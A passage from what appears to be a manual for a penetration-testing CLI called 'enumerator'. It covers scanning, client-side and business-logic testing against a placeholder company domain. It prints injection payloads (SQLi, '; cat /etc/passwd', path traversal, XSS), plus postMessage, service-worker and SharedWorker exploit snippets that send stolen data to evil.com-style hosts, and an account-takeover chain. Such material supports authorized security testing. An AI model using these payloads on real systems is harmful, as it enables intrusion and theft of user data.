| `csp` | `security csp` | CSP bypass, policy gaps |
| `cors` | `security cors` | CORS misconfig, wildcards |
| `ns-takeover` | `security ns-takeover` | NS/subdomain takeover |
| `storage-takeover` | `security storage-takeover` | Cloud storage takeover |
| `deserialization` | `security deserialization` | Insecure deserialization |
| `oauth-attacks` | `security oauth-attacks` | OAuth/OIDC flaws |
| `graphql-schema` | `security graphql-schema` | GraphQL introspection, DoS |
| `api-testing` | `security api-testing` | REST API security |
| `api-bola` | `security api-bola` | BOLA/IDOR in APIs |
| `cloud-native` | `security cloud-native` | K8s, serverless, containers |
| `crown-jewel` | `security crown-jewel` | Critical asset targeting |
| `asset-graph` | `security asset-graph` | Attack path analysis |
| `email-takeover` | `security email-takeover` | Email service takeover |
| `dnssec` | `security dnssec` | DNSSEC validation |
| `fastflux-dga` | `security fastflux-dga` | Fast flux, DGA detection |
| `cname-chain` | `security cname-chain` | CNAME chain takeover |
| `ssti` | `security ssti` | Server-side template injection |
| `prototype-pollution` | `security prototype-pollution` | Server-side PP |
| `mass-assignment` | `security mass-assignment` | Mass assignment |
| `saml-sso` | `security saml-sso` | SAML/SSO flaws |
| `websocket-security` | `security websocket-security` | WS security |
| `dom-xss` | `security dom-xss` | DOM XSS (server reflected) |
| `executive-reporting` | `security executive-reporting` | Exec summary generation |
| `ssrf-metadata` | `security ssrf-metadata` | SSRF to metadata services |
| `csp` | `security csp` | Content Security Policy |
| `cors` | `security cors` | Cross-Origin Resource Sharing |
| `ns-takeover` | `security ns-takeover` | Nameserver takeover |
| `storage-takeover` | `security storage-takeover` | Cloud storage takeover |

---

## 5.2 Running All Checks (Full Scan)

```bash
enumerator security all --target examplecorp.com \
  --program 1 --authorize --db scanner.db
```

Output (truncated):
```
[bold]auth[/bold] examplecorp.com: completed [green]2 findings[/green]
[bold]authz[/bold] api.examplecorp.com: completed [green]1 finding[/green]
[bold]misconfig[/bold] examplecorp.com: completed [green]3 findings[/green]
[bold]disclosure[/bold] dev.examplecorp.com: completed [green]1 finding[/green]
[bold]headers[/bold] examplecorp.com: completed [yellow]0 findings[/yellow]
[bold]tls[/bold] examplecorp.com: completed [green]1 finding[/green]
[bold]csp[/bold] app.examplecorp.com: completed [green]2 findings[/green]
[bold]cors[/bold] api.examplecorp.com: completed [green]1 finding[/green]
[bold]ns-takeover[/bold] dev.examplecorp.com: completed [red]1 finding[/red]
[bold]storage-takeover[/bold] examplecorp-backups: completed [red]1 finding[/red]
[bold]deserialization[/bold] api.examplecorp.com: completed [yellow]0 findings[/yellow]
[bold]oauth-attacks[/bold] sso.examplecorp.com: completed [green]1 finding[/green]
[bold]api-bola[/bold] api.examplecorp.com: completed [green]3 findings[/green]
[bold]ssrf-metadata[/bold] api.examplecorp.com: completed [green]1 finding[/green]
...
[green]All security checks complete: 47 findings across 35 categories[/green]
```

---

## 5.3 Running Specific Categories

### Authentication & Authorization

```bash
# Auth bypass, weak passwords, MFA issues
enumerator security auth --target examplecorp.com --program 1 --authorize --db scanner.db

# Authorization flaws (IDOR, RBAC bypass)
enumerator security authz --target examplecorp.com --program 1 --authorize --db scanner.db
```

### Web Security Headers & Config

```bash
# Security headers (HSTS, CSP, X-Frame-Options, etc.)
enumerator security headers --target examplecorp.com --program 1 --authorize --db scanner.db

# TLS configuration
enumerator security tls --target examplecorp.com --program 1 --authorize --db scanner.db

# CSP analysis
enumerator security csp --target examplecorp.com --program 1 --authorize --db scanner.db

# CORS misconfiguration
enumerator security cors --target examplecorp.com --program 1 --authorize --db scanner.db
```

### Takeover Checks

```bash
# Subdomain/NS takeover
enumerator security ns-takeover --target examplecorp.com --program 1 --authorize --db scanner.db

# Cloud storage takeover (S3, GCS, Azure)
enumerator security storage-takeover --target examplecorp.com --program 1 --authorize --db scanner.db

# Email service takeover
enumerator security email-takeover --target examplecorp.com --program 1 --authorize --db scanner.db
```

### API Security

```bash
# REST API testing
enumerator security api-testing --target examplecorp.com --program 1 --authorize --db scanner.db

# BOLA/IDOR in APIs
enumerator security api-bola --target examplecorp.com --program 1 --authorize --db scanner.db

# GraphQL security
enumerator security graphql-schema --target examplecorp.com --program 1 --authorize --db scanner.db
```

### Injection & Deserialization

```bash
# SSRF to metadata services
enumerator security ssrf-metadata --target examplecorp.com --program 1 --authorize --db scanner.db

# Deserialization (Java, .NET, PHP, Python, Node)
enumerator security deserialization --target examplecorp.com --program 1 --authorize --db scanner.db

# SSTI
enumerator security ssti --target examplecorp.com --program 1 --authorize --db scanner.db

# Prototype pollution (server-side)
enumerator security prototype-pollution --target examplecorp.com --program 1 --authorize --db scanner.db

# Mass assignment
enumerator security mass-assignment --target examplecorp.com --program 1 --authorize --db scanner.db
```

### Cloud & Infrastructure

```bash
# Cloud-native (K8s, serverless, containers)
enumerator security cloud-native --target examplecorp.com --program 1 --authorize --db scanner.db

# DNSSEC
enumerator security dnssec --target examplecorp.com --program 1 --authorize --db scanner.db

# Fast flux / DGA
enumerator security fastflux-dga --target examplecorp.com --program 1 --authorize --db scanner.db

# CNAME chain
enumerator security cname-chain --target examplecorp.com --program 1 --authorize --db scanner.db
```

### Advanced Attacks

```bash
# OAuth/OIDC
enumerator security oauth-attacks --target examplecorp.com --program 1 --authorize --db scanner.db

# SAML/SSO
enumerator security saml-sso --target examplecorp.com --program 1 --authorize --db scanner.db

# WebSocket
enumerator security websocket-security --target examplecorp.com --program 1 --authorize --db scanner.db

# Crown jewel targeting
enumerator security crown-jewel --target examplecorp.com --program 1 --authorize --db scanner.db

# Asset graph / attack paths
enumerator security asset-graph --target examplecorp.com --program 1 --authorize --db scanner.db
```

---

## 5.4 Subdomain Takeover Detection (Dedicated)

```bash
# Specialized takeover scanner
enumerator vuln scan --target examplecorp.com --program 1 --db scanner.db

# Check specific CNAME
enumerator takeover check --target dev.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Takeover scan complete[/green]
  Targets checked: 247
  Vulnerable: 3
  
  dev.examplecorp.com
    CNAME: dev.examplecorp.com -> github.examplecorp.io
    Provider: GitHub Pages
    Status: UNCLAIMED (404)
    [red]TAKEOVER POSSIBLE[/red]
  
  staging.examplecorp.com
    CNAME: staging.examplecorp.com -> s3-website-us-east-1.amazonaws.com
    Provider: AWS S3
    Status: BUCKET_NOT_EXIST
    [red]TAKEOVER POSSIBLE[/red]
  
  old-api.examplecorp.com
    CNAME: old-api.examplecorp.com -> herokudns.com
    Provider: Heroku
    Status: APP_NOT_FOUND
    [red]TAKEOVER POSSIBLE[/red]
```

---

## 5.5 Parameter Analysis for Injection Testing

### Discover Parameters

```bash
enumerator parameters discover --target https://api.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Parameter discovery complete[/green]
  Endpoints analyzed: 234
  Total parameters: 1,247
  
  By location:
    Query: 567
    Body (JSON): 423
    Body (Form): 189
    Path: 45
    Header: 23
  
  By type:
    String: 892
    Integer: 234
    Boolean: 67
    Array: 34
    Object: 20
  
  Interesting parameters:
    user_id, account_id, organization_id (potential IDOR)
    redirect_url, next, return_to (open redirect)
    file_path, template, include (path traversal)
    query, search, filter (injection)
    callback, jsonp (XSS)
```

### Test Parameters for Injection

```bash
enumerator parameters test --target https://api.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Parameter injection testing[/green]
  Tests run: 12,470
  Vulnerable parameters: 7
  
  SQL Injection:
    GET /api/v1/users?filter=name' -- /api/v1/users?filter=name'
    POST /api/v1/search body.query -- ' UNION SELECT --
  
  NoSQL Injection:
    POST /api/v1/users body.filter -- {"$ne": null}
  
  Command Injection:
    POST /api/v1/admin/backup body.path -- ; cat /etc/passwd
  
  Path Traversal:
    GET /api/v1/files?path=../../etc/passwd
    POST /api/v1/template body.file=../../etc/passwd
  
  XSS:
    GET /api/v1/search?q=<script>alert(1)</script>
    POST /api/v1/comments body.text=<img src=x onerror=alert(1)>
```

---

## 5.6 GraphQL Security Testing

### Introspect Schema

```bash
enumerator graphql introspect --target https://api.examplecorp.com/graphql --program 1 --db scanner.db
```

Output:
```
[green]GraphQL Schema Introspection[/green]
  Types: 47
  Queries: 23
  Mutations: 18
  Subscriptions: 2
  
  Notable types:
    User { id, email, passwordHash, roles, ssn, creditCard }
    AdminUser { id, email, permissions, apiKeys }
    Order { id, userId, items, total, creditCard }
  
  Dangerous fields:
    User.passwordHash - exposed!
    User.ssn - PII exposed!
    User.creditCard - PCI data exposed!
    AdminUser.apiKeys - secrets exposed!
```

### Test GraphQL Vulnerabilities

```bash
enumerator graphql test --target https://api.examplecorp.com/graphql --program 1 --db scanner.db
```

Output:
```
[green]GraphQL Security Testing[/green]
  Tests run: 156
  Findings: 5
  
  [red]CRITICAL[/red] Field-level authorization missing
    Query: user(id: 1) { passwordHash }
    Result: Returns hash for any user ID
  
  [red]HIGH[/red] Batch query DoS
    Query: 1000 nested user queries
    Result: 45s response, 2GB memory
  
  [yellow]MEDIUM[/red] Introspection enabled in production
  
  [yellow]MEDIUM[/red] No query depth limiting
  
  [yellow]MEDIUM[/red] No cost analysis (complexity)
```

---

## 5.7 Validation & False Positive Reduction

### Re-verify Findings (Validation Engine)

```bash
enumerator validate report --report reports/examplecorp_assessment.json \
  --config scanner/configs/examplecorp.yaml --repeats 3
```

Output:
```
[green]Validated 42 finding(s); bundles in reports/validation[/green]
  Finding 1 (XSS): STABLE - confirmed 3/3
  Finding 2 (SQLi): STABLE - confirmed 3/3
  Finding 3 (Takeover): CHANGED - bucket now claimed
  Finding 4 (Info disclosure): FALSE_POSITIVE - 0/3 confirmed
```

### Validate Specific Candidate

```bash
enumerator validate candidate --program 1 --id 7 \
  --config scanner/configs/examplecorp.yaml --db scanner.db
```

---

## 5.8 Complete Vulnerability Scanning Workflow

```bash
#!/bin/bash
# vuln_scanning.sh - Full vulnerability assessment

PROGRAM=1
TARGET=examplecorp.com
CONFIG=scanner/configs/examplecorp.yaml
DB=scanner.db

echo "[+] Full security scan (all 35 categories)..."
enumerator security all --target $TARGET --program $PROGRAM --authorize --db $DB

echo "[+] Dedicated takeover scan..."
enumerator vuln scan --target $TARGET --program $PROGRAM --db $DB

echo "[+] Parameter injection testing..."
enumerator parameters test --target https://api.$TARGET --program $PROGRAM --db $DB

echo "[+] GraphQL security..."
enumerator graphql test --target https://api.$TARGET/graphql --program $PROGRAM --db $DB

echo "[+] Validation (re-verify all findings)..."
enumerator validate report --report reports/${TARGET}_assessment.json \
  --config $CONFIG --repeats 3

echo "[+] Summary..."
enumerator findings list --program $PROGRAM --db $DB
```

---

## 5.9 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Run `security all` **overnight**. 35 categories Ã— 200 endpoints = hours.

> **âš¡ Pro Tip**: Use `--authorize` flag **every time**. Without it, scope checks block scans.

> **âš¡ Pro Tip**: `validate report` with `--repeats 3` **catches flaky findings**. Run before reporting.

> **âš ï¸ Gotcha**: Some checks **require auth profile** (auth, authz, api-bola, bola). Configure Chapter 1 first.

> **âš ï¸ Gotcha**: `ssrf-metadata` **only works** on cloud hosts (AWS/GCP/Azure metadata IPs).

> **âš ï¸ Gotcha**: `ns-takeover` and `storage-takeover` **attempt registration**. Use `--dry-run` if available.

> **âš ï¸ Gotcha**: GraphQL introspection **may be disabled** in production. Test anyway - sometimes enabled.

> **âš ï¸ Gotcha**: Parameter testing **generates massive traffic**. Use `speed: deep` for production.

> **ðŸ”— Handoff**: Chapter 6 (Client-Side) consumes:
> - XSS findings â†’ DOM XSS verification
> - CSP findings â†’ CSP bypass attempts
> - Prototype pollution â†’ client-side PP testing
> - Storage findings â†’ sensitive data exposure

> **ðŸ”— Handoff**: Chapter 7 (Business Logic) consumes:
> - AuthZ findings â†’ workflow bypass testing
> - IDOR/BOLA â†’ business logic IDOR
> - Mass assignment â†’ state manipulation
> - API findings â†’ race condition testing


---

# Chapter 6: Client-Side Security Testing

## Phase Overview

- **When**: Day 4-5 - Parallel with or after vuln scanning (Chapter 5)
- **Prerequisites**: Web mapping complete (Chapter 4), target URLs identified
- **Time**: 60-120 minutes per target application
- **Deliverables**:
  - CSP bypass proofs
  - DOM XSS PoCs with sources/sinks
  - Prototype pollution exploitation
  - PostMessage handler exploits
  - Template injection PoCs
  - Sensitive data in storage
  - Service Worker / WASM / Worker analysis

> **ðŸ”— Handoff**: Consumes Chapter 4 client-side surface data. Feeds Chapter 12 (finding management) with client-side specific findings.

---

## 6.1 Quick Reference Table

| Test | Command | Target | Output |
|------|---------|--------|--------|
| Full client-side scan | `clientside scan` | URL | All categories |
| CSP analysis | `clientside csp` | URL | Policy, bypasses |
| Prototype pollution | `clientside prototype-pollution` | URL | Sinks, test vectors |
| DOM XSS | `clientside dom-xss` | URL | Sourcesâ†’sinks |
| PostMessage | `clientside postmessage` | URL | Handlers, origin checks |
| Template injection | `clientside template-injection` | URL | Engines, unsafe usage |
| Storage analysis | `clientside storage` | URL | LocalStorage, IndexedDB, cookies |
| Service Worker | `clientside sw` | URL | Registrations, risks |
| WASM analysis | `clientside wasm` | URL | Modules, imports |
| Web Workers | `clientside workers` | URL | Workers, messages |

---

## 6.2 Full Client-Side Scan

```bash
enumerator clientside scan --target https://app.examplecorp.com --program 1 --db scanner.db
```

Runs all 10 categories sequentially. Output summary:
```
[green]Client-side security scan complete for https://app.examplecorp.com[/green]
  CSP: 3 issues (unsafe-inline, missing frame-ancestors)
  Prototype Pollution: 12 sinks (3 high confidence)
  DOM XSS: 47 sinks (5 critical: innerHTML, eval)
  PostMessage: 3 handlers (1 no origin check)
  Template Injection: 23 templates (2 unsafe {{{ }}})
  Storage: 12 LocalStorage keys (2 sensitive: JWT, PII)
  Service Workers: 2 (1 admin scope - HIGH RISK)
  WASM: 3 modules (1 modifies globals)
  Workers: 4 (1 shared worker)
  
  Total findings: 18 (4 critical, 6 high, 8 medium)
```

---

## 6.3 Content Security Policy (CSP) Deep Dive

### Analyze CSP

```bash
enumerator clientside csp --target https://app.examplecorp.com --program 1 --db scanner.db
```

### CSP Bypass Testing

The tool automatically tests bypasses for each directive:

| Directive | Bypass Tested | Example |
|-----------|---------------|---------|
| `script-src` | `unsafe-inline`, `unsafe-eval`, `strict-dynamic`, nonce bypass | `<script nonce=x>alert(1)</script>` |
| `style-src` | `unsafe-inline`, data: URI | `<style>@import 'data:,x{}</style>` |
| `img-src` | data:, blob:, filesystem: | `<img src="data:image/svg,<svg onload=alert(1)>"` |
| `font-src` | data: | `@font-face{src:url(data:...)}` |
| `connect-src` | WebSocket, EventSource, fetch | `new WebSocket('wss://evil.com')` |
| `frame-src` | iframe sandbox escape | `<iframe srcdoc="<script>alert(1)</script>">` |
| `object-src` | plugin bypass | `<object data="evil.swf">` |
| `base-uri` | base tag injection | `<base href="https://evil.com/">` |
| `form-action` | form hijacking | `<form action="https://evil.com/">` |

### CSP Report-Only Mode Testing

```bash
# If target uses CSP report-only, test both
enumerator clientside csp --target https://app.examplecorp.com --program 1 --db scanner.db --mode both
```

---

## 6.4 Prototype Pollution - Exploitation

### Find Sinks

```bash
enumerator clientside prototype-pollution --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Exploitation Vectors

**Query String:**
```bash
# Test in browser console
?__proto__[polluted]=1
?constructor[prototype][polluted]=1
?__proto__.polluted=1
```

**JSON Body:**
```json
{
  "__proto__": { "polluted": true },
  "constructor": { "prototype": { "polluted": true } }
}
```

**Headers:**
```http
X-Forwarded-Proto: __proto__[polluted]=1
```

### Verify Pollution

```javascript
// In browser console after injection
console.log(polluted);                    // true
console.log({}.polluted);                 // true
console.log(Object.prototype.polluted);   // true

// Check for gadget chains
Object.keys(Object.prototype).filter(k => typeof window[k] === 'function')
```

### Gadget Chains (Auto-Detected)

| Library | Gadget | Impact |
|---------|--------|--------|
| jQuery | `$.extend(true, {}, polluted)` | XSS via `html()` |
| Lodash | `_.merge({}, polluted)` | RCE via `template` |
| AngularJS | `$parse` pollution | Sandbox escape |
| React | `createElement` props | XSS via `dangerouslySetInnerHTML` |
| Vue | `mergeOptions` | Component injection |

---

## 6.5 DOM XSS - Source to Sink Tracing

### Find DOM XSS

```bash
enumerator clientside dom-xss --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Sources Tracked

| Source | Example | Risk |
|--------|---------|------|
| `location.hash` | `#<img src=x onerror=alert(1)>` | High |
| `location.search` | `?q=<script>alert(1)</script>` | High |
| `location.href` | Full URL manipulation | Medium |
| `document.referrer` | Referrer header | Medium |
| `window.name` | Cross-window | Low |
| `localStorage` | `localStorage.getItem('x')` | High |
| `sessionStorage` | `sessionStorage.getItem('x')` | High |
| `postMessage.data` | `event.data` | High |
| `URLSearchParams` | `new URLSearchParams(location.search)` | High |

### Sinks Tracked (Criticality Order)

| Sink | Example | Criticality |
|------|---------|-------------|
| `eval()` | `eval(userInput)` | CRITICAL |
| `new Function()` | `new Function(userInput)()` | CRITICAL |
| `setTimeout()` | `setTimeout(userInput, 0)` | CRITICAL |
| `setInterval()` | `setInterval(userInput, 1000)` | CRITICAL |
| `innerHTML` | `el.innerHTML = userInput` | HIGH |
| `outerHTML` | `el.outerHTML = userInput` | HIGH |
| `document.write()` | `document.write(userInput)` | HIGH |
| `document.writeln()` | `document.writeln(userInput)` | HIGH |
| `insertAdjacentHTML()` | `el.insertAdjacentHTML('beforeend', userInput)` | HIGH |
| `jQuery.html()` | `$(sel).html(userInput)` | HIGH |
| `jQuery.append()` | `$(sel).append(userInput)` | HIGH |
| `element.src` | `img.src = userInput` | MEDIUM |
| `element.href` | `a.href = userInput` | MEDIUM |
| `setAttribute()` | `el.setAttribute('x', userInput)` | MEDIUM |

### Exploitation Workflow

```bash
# 1. Identify sourceâ†’sink path from tool output
# 2. Craft payload for specific source
# 3. Test in browser

# Example: location.hash â†’ innerHTML
# URL: https://app.examplecorp.com/dashboard#<img src=x onerror=alert(1)>
# Sink: document.getElementById('content').innerHTML = location.hash.slice(1)
```

---

## 6.6 PostMessage Handler Exploitation

### Analyze Handlers

```bash
enumerator clientside postmessage --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Exploit Missing Origin Check

```javascript
// If handler has NO origin check:
// Target page: https://app.examplecorp.com/dashboard

// Attacker page: https://evil.com/exploit.html
<iframe src="https://app.examplecorp.com/dashboard" id="target"></iframe>
<script>
  window.frames[0].postMessage({
    type: "execute",
    code: "alert(document.domain)"
  }, "*");  // Wildcard - no origin validation!
</script>
```

### Exploit Weak Origin Check

```javascript
// If check is: event.origin.startsWith("https://")
// Attacker registers: https://app.examplecorp.com.evil.com/
// Or uses: https://app.examplecorp.com.attacker.com
```

### PostMessage XSS via Data

```javascript
// Handler does: eval(event.data.payload)
// Send:
target.postMessage({
  payload: "fetch('/api/user').then(r=>r.json()).then(d=>exfil(d))"
}, "https://app.examplecorp.com");
```

---

## 6.7 Client-Side Template Injection

### Analyze Templates

```bash
enumerator clientside template-injection --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Exploitation by Engine

**Handlebars (Triple-stash `{{{ }}}`):**
```handlebars
{{{user.bio}}}
<!-- Payload: <img src=x onerror=alert(1)> -->
```

**Vue.js (v-html):**
```vue
<div v-html="user.bio"></div>
<!-- Payload: <img src=x onerror=alert(1)> -->
```

**AngularJS (ng-bind-html):**
```html
<div ng-bind-html="user.bio"></div>
<!-- Requires $sce.trustAsHtml bypass -->
```

**React (dangerouslySetInnerHTML):**
```jsx
<div dangerouslySetInnerHTML={{__html: user.bio}} />
```

**Mustache (unescaped):**
```mustache
{{& user.bio}}
<!-- or -->
{{{user.bio}}}
```

---

## 6.8 Web Storage - Sensitive Data Exposure

### Analyze Storage

```bash
enumerator clientside storage --target https://app.examplecorp.com --program 1 --db scanner.db
```

### What to Look For

| Storage | Key Pattern | Risk | Example |
|---------|-------------|------|---------|
| LocalStorage | `token`, `jwt`, `auth` | CRITICAL | `eyJhbGciOiJIUzI1NiIs...` |
| LocalStorage | `user`, `profile`, `account` | HIGH | `{"email":"...","ssn":"..."}` |
| LocalStorage | `cart`, `checkout`, `payment` | HIGH | `{"card":"4111..."}` |
| SessionStorage | `csrf`, `token` | MEDIUM | `csrf_abc123` |
| IndexedDB | `documents`, `files`, `cache` | HIGH | Encrypted? Keys in LS? |
| Cookies | No `HttpOnly`, `Secure`, `SameSite` | MEDIUM | `session=abc; Path=/` |

### Extraction PoC

```javascript
// Run in browser console
// Dump all LocalStorage
Object.entries(localStorage).forEach(([k,v]) => console.log(k, v));

// Check for JWT
Object.values(localStorage).filter(v => v.startsWith('eyJ')).forEach(jwt => {
  const payload = JSON.parse(atob(jwt.split('.')[1]));
  console.log('JWT claims:', payload);
});

// Check IndexedDB
indexedDB.databases().then(dbs => dbs.forEach(db => 
  console.log('DB:', db.name)
));
```

---

## 6.9 Service Worker Security

### Analyze SW

```bash
enumerator clientside sw --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Attack Vectors

| Vector | Description | Impact |
|--------|-------------|--------|
| **Stale SW** | No update check, serves old code | Persistent XSS |
| **Admin scope SW** | SW on `/admin/*` scope | Privileged access |
| **Cache poisoning** | Cache malicious responses | Persistent XSS |
| **Push notification abuse** | Subscribe users to spam | UX abuse |
| **Background sync** | Exfiltrate data offline | Data theft |

### Exploit Stale SW

```javascript
// 1. Register malicious SW
navigator.serviceWorker.register('/evil-sw.js', {scope: '/'})

// 2. evil-sw.js
self.addEventListener('fetch', e => {
  if (e.request.url.includes('/api/')) {
    e.respondWith(new Response('HACKED', {status: 200}));
  }
});

// 3. Victim visits - SW intercepts all /api/* calls
```

---

## 6.10 WebAssembly Security

### Analyze WASM

```bash
enumerator clientside wasm --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Dangerous Imports to Flag

| Import | Risk | Example |
|--------|------|---------|
| `eval` | Code execution | `imports.eval = eval` |
| `Function` | Dynamic code | `imports.Function = Function` |
| `WebAssembly.instantiate` | Nested WASM | Chain loading |
| `document.*` | DOM access | `imports.document = document` |
| `fetch` | Network | `imports.fetch = fetch` |
| `localStorage` | Data access | `imports.localStorage = localStorage` |
| `crypto.getRandomValues` | Entropy | Crypto bypass |

### Integrity Verification

```bash
# Verify WASM hasn't been modified
# Compare hash with known good version
sha256sum /path/to/module.wasm
```

---

## 6.11 Web Workers Security

### Analyze Workers

```bash
enumerator clientside workers --target https://app.examplecorp.com --program 1 --db scanner.db
```

### SharedWorker Risks

```javascript
// SharedWorker = cross-tab communication
// Attack: Tab A (victim) + Tab B (attacker) share worker

// Attacker page:
const worker = new SharedWorker('/static/js/worker-sync.js');
worker.port.postMessage({type: 'exfil', data: localStorage});
worker.port.onmessage = e => console.log('Stolen:', e.data);
```

---

## 6.12 Complete Client-Side Testing Workflow

```bash
#!/bin/bash
# client_side_testing.sh

TARGET=https://app.examplecorp.com
PROGRAM=1
DB=scanner.db

echo "[+] Full client-side scan..."
enumerator clientside scan --target $TARGET --program $PROGRAM --db $DB

echo "[+] Deep CSP analysis..."
enumerator clientside csp --target $TARGET --program $PROGRAM --db $DB

echo "[+] Prototype pollution exploitation..."
enumerator clientside prototype-pollution --target $TARGET --program $PROGRAM --db $DB

echo "[+] DOM XSS sourceâ†’sink tracing..."
enumerator clientside dom-xss --target $TARGET --program $PROGRAM --db $DB

echo "[+] PostMessage handler testing..."
enumerator clientside postmessage --target $TARGET --program $PROGRAM --db $DB

echo "[+] Template injection..."
enumerator clientside template-injection --target $TARGET --program $PROGRAM --db $DB

echo "[+] Storage analysis..."
enumerator clientside storage --target $TARGET --program $PROGRAM --db $DB

echo "[+] Service Worker..."
enumerator clientside sw --target $TARGET --program $PROGRAM --db $DB

echo "[+] WASM modules..."
enumerator clientside wasm --target $TARGET --program $PROGRAM --db $DB

echo "[+] Web Workers..."
enumerator clientside workers --target $TARGET --program $PROGRAM --db $DB
```

---

## 6.13 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Run `clientside scan` first for overview, then deep-dive individual categories.

> **âš¡ Pro Tip**: DOM XSS **requires manual verification**. Tool traces static code; runtime may differ.

> **âš¡ Pro Tip**: PostMessage exploits **need a delivery mechanism** (iframe, window.open, link).

> **âš ï¸ Gotcha**: CSP analysis **only works** if server sends CSP header. Missing CSP = finding.

> **âš ï¸ Gotcha**: Prototype pollution **may not be exploitable** without gadget chain. Verify in browser.

> **âš ï¸ Gotcha**: Template injection **depends on engine config**. Handlebars safe by default unless `{{{ }}}`.

> **âš ï¸ Gotcha**: Service Workers **persist across sessions**. Clear `navigator.serviceWorker.getRegistrations()` between tests.

> **âš ï¸ Gotcha**: WASM analysis is **static only**. Dynamic imports at runtime not detected.

> **ðŸ”— Handoff**: Chapter 12 (Findings) consumes:
> - CSP bypasses â†’ report with PoC HTML
> - DOM XSS â†’ sourceâ†’sink trace + payload
> - Prototype pollution â†’ gadget chain + payload
> - PostMessage â†’ origin check bypass + exploit
> - Storage â†’ data classification (PII, secrets, tokens)
> - SW/WASM/Workers â†’ architectural risk findings


---

# Chapter 7: Business Logic & Supply Chain

## Phase Overview

- **When**: Day 5-7 - After automated scanning complete (Chapters 5-6)
- **Prerequisites**: Full application understanding, auth profiles, API specs, user workflows mapped
- **Time**: 4-16 hours (highly manual, context-dependent)
- **Deliverables**:
  - Business logic flaw PoCs with workflow diagrams
  - Race condition exploits
  - Supply chain compromise evidence
  - API abuse demonstrations
  - Authorization bypass chains

> **ðŸ”— Handoff**: Consumes Chapter 5 authz/bola findings, Chapter 6 client-side flaws. Feeds Chapter 11 (attack paths), Chapter 12 (findings).

---

## 7.1 Business Logic Testing Framework

### Quick Reference

| Test Category | CLI Command | Manual Required |
|---------------|-------------|-----------------|
| Workflow bypass | N/A (manual) | Yes |
| Race conditions | `tasks execute --race` | Partial |
| IDOR/BOLA chains | `security api-bola` | Yes |
| State manipulation | N/A (manual) | Yes |
| Business constraints | N/A (manual) | Yes |
| Supply chain | `dependency analyze` | Yes |
| API abuse | `api-testing` + manual | Yes |
| Feature misuse | N/A (manual) | Yes |

---

## 7.2 Workflow Bypass Testing

### Map Business Workflows

```bash
# Export API endpoints with workflows
enumerator endpoints list --program 1 --db scanner.db --format json > endpoints.json

# Group by workflow
python3 -c "
import json
data = json.load(open('endpoints.json'))
workflows = {}
for ep in data:
    wf = ep.get('workflow', 'unknown')
    workflows.setdefault(wf, []).append(ep)
for wf, eps in workflows.items():
    print(f'{wf}: {len(eps)} endpoints')
"
```

### Common Bypass Patterns

| Pattern | Description | Test |
|---------|-------------|------|
| **Step skipping** | Direct call to step N without completing 1..N-1 | Call `/checkout/confirm` without `/checkout/shipping` |
| **Parameter tampering** | Modify hidden/readonly fields | Change `price=0` in order submit |
| **State confusion** | Reuse tokens across contexts | Use password reset token for email change |
| **Force browsing** | Access unauthorized URLs | `/admin/delete-user?id=123` as regular user |
| **Replay attacks** | Reuse signed requests | Replay payment confirmation |

### Workflow Bypass PoC Template

```bash
# 1. Normal flow
curl -X POST https://app.examplecorp.com/api/v1/cart/add \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"product_id": 1, "quantity": 1}'

curl -X POST https://app.examplecorp.com/api/v1/checkout/shipping \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"address_id": 5}'

# 2. Bypass: Direct to payment
curl -X POST https://app.examplecorp.com/api/v1/checkout/payment \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"payment_method_id": 3, "amount": 0}'  # PRICE TAMPERING
```

---

## 7.3 Race Condition Testing

### CLI-Assisted Race Testing

```bash
# Create race condition task
enumerator tasks create --name "race-condition-checkout" \
  --type race-condition \
  --target https://api.examplecorp.com \
  --program 1 \
  --config '{
    "endpoint": "/api/v1/checkout/confirm",
    "method": "POST",
    "headers": {"Authorization": "Bearer {{TOKEN}}"},
    "body": {"cart_id": "{{CART_ID}}", "promo_code": "SAVE50"},
    "concurrency": 50,
    "iterations": 100
  }' \
  --db scanner.db
```

### Execute Race Test

```bash
enumerator tasks execute --id race-condition-checkout --db scanner.db
```

Output:
```
[green]Race condition test complete[/green]
  Total requests: 5,000 (50 concurrent Ã— 100 iterations)
  Success: 4,987
  Errors: 13
  
  Race condition DETECTED:
    Promo code "SAVE50" applied 47 times (should be 1)
    Total discount: $2,350 (expected: $50)
    
  Root cause: Non-atomic promo validation + application
  Affected: All promo code endpoints
```

### Manual Race Testing (Burp Suite / Custom)

```python
# race_test.py
import asyncio
import aiohttp

async def race_checkout(session, cart_id, token):
    async with session.post(
        'https://api.examplecorp.com/api/v1/checkout/confirm',
        headers={'Authorization': f'Bearer {token}'},
        json={'cart_id': cart_id, 'promo_code': 'SAVE50'}
    ) as resp:
        return await resp.json()

async def main():
    token = "YOUR_TOKEN"
    cart_id = "CART_123"
    
    connector = aiohttp.TCPConnector(limit=100)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [race_checkout(session, cart_id, token) for _ in range(100)]
        results = await asyncio.gather(*tasks)
        
        success = sum(1 for r in results if r.get('promo_applied'))
        print(f"Promo applied {success}/100 times")

asyncio.run(main())
```

---

## 7.4 IDOR/BOLA Chains

### From Automated Findings to Chains

```bash
# Get BOLA findings
enumerator findings list --program 1 --category api-bola --db scanner.db

# Output: 3 findings
#   Finding 1: GET /api/v1/users/{id}/orders - IDOR
#   Finding 2: PUT /api/v1/accounts/{id} - BOLA
#   Finding 3: DELETE /api/v1/documents/{id} - BOLA
```

### Chain Building

```bash
# Test chaining: User A's order â†’ User B's account â†’ User C's documents
# 1. Get User B's account ID via User A's orders
curl -H "Authorization: Bearer $TOKEN_A" \
  https://api.examplecorp.com/api/v1/users/2/orders
# Response includes: {"account_id": "acc_456"}

# 2. Use account_id to access account (BOLA)
curl -X PUT -H "Authorization: Bearer $TOKEN_A" \
  https://api.examplecorp.com/api/v1/accounts/acc_456 \
  -d '{"email": "attacker@evil.com"}'

# 3. Chain to documents
curl -X DELETE -H "Authorization: Bearer $TOKEN_A" \
